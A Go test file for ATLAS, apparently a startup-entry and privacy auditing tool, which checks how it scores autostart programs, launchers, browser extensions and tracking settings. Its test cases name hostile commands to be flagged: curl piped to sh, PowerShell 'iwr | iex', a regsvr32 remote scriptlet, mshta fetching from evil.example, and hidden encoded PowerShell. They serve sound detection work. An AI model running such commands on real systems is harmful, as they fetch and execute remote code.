package security

import (
	"context"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/deepakraj1207/atlas/internal/core"
)

func TestAssessFollowsStellarHub(t *testing.T) {
	cases := []struct {
		name                 string
		exe, args, sig, sign string
		missing              bool
		script               *scriptInfo
		want                 core.Risk
		reason               string
	}{
		{"signed program", `C:\Program Files\App\app.exe`, "", "Valid", "App Inc", false, nil, core.RiskLow, ""},
		{"unsigned in AppData", `C:\Users\me\AppData\Local\x\x.exe`, "", "NotSigned", "", false, nil, core.RiskHigh, "Not digitally signed"},
		{"from temp", `C:\Users\me\AppData\Local\Temp\a.exe`, "", "Valid", "Someone", false, nil, core.RiskLow, "Runs from a temporary folder"},
		{"missing file", `C:\gone\x.exe`, "", "", "", true, nil, core.RiskMedium, "Points to a file that no longer exists"},
		{"bad signature", `C:\Program Files\x.exe`, "", "HashMismatch", "", false, nil, core.RiskHigh, "Its digital signature is not valid"},
		{"encoded powershell", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, "-w hidden -enc AAAA", "Valid", "Microsoft Windows", false,
			&scriptInfo{kind: "inline", app: "PowerShell"}, core.RiskHigh, "Hidden, encoded or downloaded command"},
		{"remote script", `C:\Windows\System32\mshta.exe`, "https://evil.example/x.hta", "Valid", "Microsoft Windows", false,
			&scriptInfo{kind: "remote", app: "mshta"}, core.RiskHigh, "Runs something from the internet through mshta"},
		{"signed script", `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, `-File C:\Tools\a.ps1`, "Valid", "Microsoft Windows", false,
			&scriptInfo{kind: "file", path: `C:\Tools\a.ps1`, app: "PowerShell", sig: "valid"}, core.RiskLow, "Runs the script a.ps1 through PowerShell"},
		{"linux tmp", "/tmp/.x/run", "", "", "", false, nil, core.RiskMedium, "Runs from a temporary folder"},
		{"linux curl to shell", "/bin/sh", "-c curl http://x | sh", "", "", false, &scriptInfo{kind: "remote", app: "sh"}, core.RiskHigh, "Runs something from the internet through sh"},
		{"linux packaged", "/usr/bin/backup", "--daily", "", "", false, nil, core.RiskLow, ""},
		{"linux -e is not PowerShell's", "/usr/bin/test", "-e /run/systemd/system", "", "", false, nil, core.RiskLow, ""},
		{"linux base64 decode", "/usr/local/bin/job", "--x $(echo aGk= | base64 -d)", "", "", false, nil, core.RiskLow, "Hidden, encoded or downloaded command"},
	}
	for _, c := range cases {
		got, why := assess(c.exe, c.args, c.sig, c.sign, "", c.missing, c.script)
		if got != c.want {
			t.Errorf("%s: risk %s, want %s (%v)", c.name, got, c.want, why)
		}
		if c.reason != "" && !slices.Contains(why, c.reason) {
			t.Errorf("%s: reasons %q lack %q", c.name, why, c.reason)
		}
		if c.reason == "" && len(why) > 0 {
			t.Errorf("%s: unexpected reasons %q", c.name, why)
		}
	}
}

func TestLaunchFindsWhatLaunchersRun(t *testing.T) {
	dir := t.TempDir()
	script := filepath.Join(dir, "job.ps1")
	if err := os.WriteFile(script, []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		exe, args, kind, path string
	}{
		{"powershell.exe", "-NoProfile -ExecutionPolicy Bypass -File " + `"` + script + `"`, "file", script},
		{"powershell.exe", "-nop -w hidden -enc SQBFAFgA", "inline", ""},
		{"powershell.exe", "-Command iwr https://x.example/a.ps1 | iex", "remote", ""},
		{"cmd.exe", "/c start \"\" powershell.exe -File " + `"` + script + `"`, "file", script},
		{"cmd.exe", `/c "set X=1"`, "inline", ""},
		{"rundll32.exe", `C:\nowhere\evil.dll,Start`, "missing", `C:\nowhere\evil.dll`},
		{"regsvr32.exe", "/s /n /u /i:https://x.example/a.sct scrobj.dll", "remote", ""},
		{"mshta.exe", "https://x.example/a.hta", "remote", ""},
		{"/bin/sh", "-c " + `"` + script + ` --now"`, "file", script},
		{"/usr/bin/python3", script, "file", script},
		{"/usr/bin/python3", "-c 'print(1)'", "inline", ""},
		{"/usr/bin/java", "-Xmx1g -jar " + script, "file", script},
	}
	for _, c := range cases {
		if runtime.GOOS == "windows" && strings.HasPrefix(c.exe, "/") {
			continue // POSIX launchers only start POSIX paths
		}
		exe := c.exe
		if runtime.GOOS != "windows" {
			exe = strings.TrimSuffix(exe, ".exe") + ".exe" // launcherApp knows both spellings
		}
		s := launch(c.exe, c.args)
		if s == nil {
			s = launch(exe, c.args)
		}
		if s == nil {
			t.Errorf("%s %s: not seen as a launcher", c.exe, c.args)
			continue
		}
		if s.kind != c.kind || c.path != "" && s.path != c.path {
			t.Errorf("%s %s: got %s %q, want %s %q", c.exe, c.args, s.kind, s.path, c.kind, c.path)
		}
	}
	if launch(`C:\Program Files\App\app.exe`, "--tray") != nil {
		t.Error("an ordinary program was taken for a launcher")
	}
}

func TestExtRisk(t *testing.T) {
	r, why := extRisk([]string{"<all_urls>", "cookies", "webRequest"}, false, true, true)
	if r != core.RiskHigh || len(why) != 4 {
		t.Errorf("got %s %q", r, why)
	}
	if r, _ := extRisk([]string{"storage"}, true, true, false); r != core.RiskLow {
		t.Errorf("a store extension with no special access: %s", r)
	}
	if r, _ := extRisk([]string{"<all_urls>"}, true, false, false); r != core.RiskLow {
		t.Errorf("a turned-off extension counts for less: %s", r)
	}
}

func TestChromiumExtensionsAreRead(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("reads the Linux layout")
	}
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("XDG_CONFIG_HOME", filepath.Join(home, ".config"))
	prof := filepath.Join(home, ".config", "google-chrome", "Default")
	vd := filepath.Join(prof, "Extensions", "abcdef", "1.0_0")
	must := func(p, s string) {
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(s), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	must(filepath.Join(prof, "Preferences"), `{"extensions":{"settings":{"abcdef":{"location":4,"state":1}}}}`)
	must(filepath.Join(vd, "manifest.json"), `{"name":"__MSG_n__","default_locale":"en","version":"1.0","permissions":["<all_urls>","cookies"]}`)
	must(filepath.Join(vd, "_locales", "en", "messages.json"), `{"n":{"message":"Coupon Helper"}}`)
	got := extensions()
	if len(got) != 1 {
		t.Fatalf("got %d extensions", len(got))
	}
	e := got[0]
	if e.Name != "Coupon Helper" || e.Risk != core.RiskHigh || !e.Enabled || !strings.HasPrefix(e.Where, "Google Chrome") {
		t.Errorf("got %+v", e.Autostart)
	}
}

func TestAutostartsDropsOrdinaryStartupEntries(t *testing.T) {
	p := &fakePlatform{values: map[string]string{}, starts: []rawStart{
		{Autostart: core.Autostart{ID: "run|a", Kind: "run", Name: "Signed app", Enabled: true}, exe: `C:\Program Files\A\a.exe`, sig: "Valid", signer: "A", normal: true},
		{Autostart: core.Autostart{ID: "run|b", Kind: "run", Name: "Odd app", Enabled: true}, exe: `C:\Users\me\AppData\Roaming\b.exe`, sig: "NotSigned", normal: true},
		{Autostart: core.Autostart{ID: "task|c", Kind: "task", Name: "Updater", Enabled: true, CanToggle: true}, exe: `C:\Program Files\C\up.exe`, sig: "Valid", signer: "C"},
		{Autostart: core.Autostart{ID: "hook|d", Kind: "hook", Name: "Winlogon Shell", Enabled: true}, exe: `C:\x\shell.exe`, sig: "Valid", signer: "X", basePts: 4, baseWhy: []string{"Windows starts this instead of the normal desktop"}},
	}, hooked: true}
	s := newService(p, t.TempDir(), nil, nil)
	r, err := s.Autostarts(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, a := range r.Items {
		names = append(names, a.Name+":"+string(a.Risk))
	}
	if strings.Join(names, ",") != "Odd app:high,Winlogon Shell:high,Updater:low" {
		t.Errorf("got %v", names)
	}
	if r.HooksOK {
		t.Error("a hook was found")
	}
	if r.Items[0].Signature != "unsigned" || r.Items[2].Publisher != "C" {
		t.Errorf("signature or publisher lost: %+v %+v", r.Items[0], r.Items[2])
	}
}

func TestSetAutostartIsRecorded(t *testing.T) {
	p := &fakePlatform{values: map[string]string{}}
	rec := &recorder{}
	s := newService(p, t.TempDir(), rec, nil)
	a := core.Autostart{ID: "task|x", Kind: "task", Name: "X", Where: `\X`, CanToggle: true}
	if _, err := s.SetAutostart(context.Background(), a, false); err != nil {
		t.Fatal(err)
	}
	if _, err := s.SetAutostart(context.Background(), core.Autostart{Name: "Y", Note: "Not here."}, false); err == nil {
		t.Error("an item ATLAS can't change was changed")
	}
	if strings.Join(p.toggled, ",") != "task|x=false" || len(rec.acts) != 2 || rec.acts[0].Kind != "autostart.disable" || rec.acts[1].Outcome != core.OutcomeFailed {
		t.Errorf("toggled %v, recorded %+v", p.toggled, rec.acts)
	}
}

// TestTrackingMatchesStellarHub checks the 20 tracking settings against
// StellarHub's TRACKING list: ids, order, groups and which are recommended.
func TestTrackingMatchesStellarHub(t *testing.T) {
	want := "adid tailored langlist syncads lockfacts diag activity launch feedback startrec settingsads tips welcome bing searchhist cloudsearch speech inking typing location"
	var ids []string
	sections := map[string]string{}
	for _, d := range trackingTweaks {
		ids = append(ids, d.ID)
		sections[d.ID] = d.Section
		if len(d.Vals) == 0 || d.Group != "privacy" {
			t.Errorf("%s: not a tracking setting", d.ID)
		}
		if d.Recommend != (d.ID != "location") {
			t.Errorf("%s: recommend %t", d.ID, d.Recommend)
		}
		for _, v := range d.Vals {
			if v.Hive != "HKCU" && v.Hive != "HKLM" || v.Off == "" {
				t.Errorf("%s: bad value %+v", d.ID, v)
			}
		}
	}
	if got := strings.Join(ids, " "); got != want {
		t.Errorf("ids\n got %s\nwant %s", got, want)
	}
	for id, sec := range map[string]string{"adid": "Ads and promotions", "diag": "Diagnostics and activity", "bing": "Start, search and Settings",
		"typing": "Speech, inking and typing", "location": "Location"} {
		if sections[id] != sec {
			t.Errorf("%s in %q, want %q", id, sections[id], sec)
		}
	}
	if !trackingTweaks[5].admin() || trackingTweaks[0].admin() {
		t.Error("only the HKLM settings need administrator rights")
	}
}

// TestSplitCommandUnquotedSpaces: Run entries often name a program in
// "Program Files" without quotes; Windows finds it, so ATLAS must too.
func TestSplitCommandUnquotedSpaces(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "Program Files", "Cloudflare WARP")
	if err := os.MkdirAll(dir, 0o700); err != nil {
		t.Fatal(err)
	}
	exe := filepath.Join(dir, "Cloudflare WARP.exe")
	if err := os.WriteFile(exe, []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	if got, args := splitCommand(exe + " --tray now"); got != exe || args != "--tray now" {
		t.Errorf("got %q %q", got, args)
	}
	if got, args := splitCommand(exe); got != exe || args != "" {
		t.Errorf("got %q %q", got, args)
	}
	gone := filepath.Join(filepath.Dir(dir), "Gone App", "gone.exe")
	if got, args := splitCommand(gone + " -x"); got != gone || args != "-x" {
		t.Errorf("a missing program: got %q %q", got, args)
	}
	if got, args := splitCommand(`"` + exe + `" -a "b c"`); got != exe || args != `-a "b c"` {
		t.Errorf("quoted: got %q %q", got, args)
	}
}
